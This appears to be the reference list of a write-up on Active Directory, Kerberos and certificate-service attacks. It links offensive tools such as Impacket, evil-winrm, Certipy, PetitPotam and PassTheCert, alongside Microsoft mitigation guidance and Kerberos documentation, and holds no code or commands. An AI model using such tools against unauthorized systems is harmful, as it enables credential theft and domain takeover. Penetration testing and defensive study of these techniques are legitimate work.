- [Impacket](https://github.com/SecureAuthCorp/impacket) — `psexec`, `smbexec`, `wmiexec`, `atexec`, `getTGT`, `ticketConverter`
- [NetExec](https://www.netexec.wiki/) · [evil-winrm](https://github.com/Hackplayers/evil-winrm)
- [KeyTabExtract](https://github.com/sosdave/KeyTabExtract) · [Linikatz](https://github.com/CiscoCXSecurity/linikatz)
- Certificates: [Certified Pre-Owned](https://www.specterops.io/assets/resources/Certified_Pre-Owned.pdf) · [Certipy + wiki](https://github.com/ly4k/Certipy/wiki) · [PKINITtools](https://github.com/dirkjanm/PKINITtools) ([write-up](https://dirkjanm.io/ntlm-relaying-to-ad-certificate-services/)) · [pywhisker](https://github.com/ShutdownRepo/pywhisker) · [printerbug.py](https://github.com/dirkjanm/krbrelayx/blob/master/printerbug.py) · [PetitPotam](https://github.com/topotam/PetitPotam)
- [PassTheCert](https://github.com/AlmondOffSec/PassTheCert) ([blog](https://offsec.almond.consulting/authenticating-with-certificates-when-pkinit-is-not-supported.html)) · [Shadow Credentials](https://posts.specterops.io/shadow-credentials-abusing-key-trust-account-mapping-for-takeover-8ee1a53566ab) · [AD CS relay mitigation (KB5005413)](https://support.microsoft.com/en-us/topic/kb5005413-mitigating-ntlm-relay-attacks-on-active-directory-certificate-services-ad-cs-3612b773-4043-4aa9-b23d-b87910cd3429)
- [ccache definition](https://web.mit.edu/kerberos/krb5-1.12/doc/basic/ccache_def.html) · [RHEL Windows Integration Guide](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/7/html/windows_integration_guide/ch-configuring_authentication)
- [Logon type reference](https://eventlogxp.com/blog/logon-type-what-does-it-mean/)
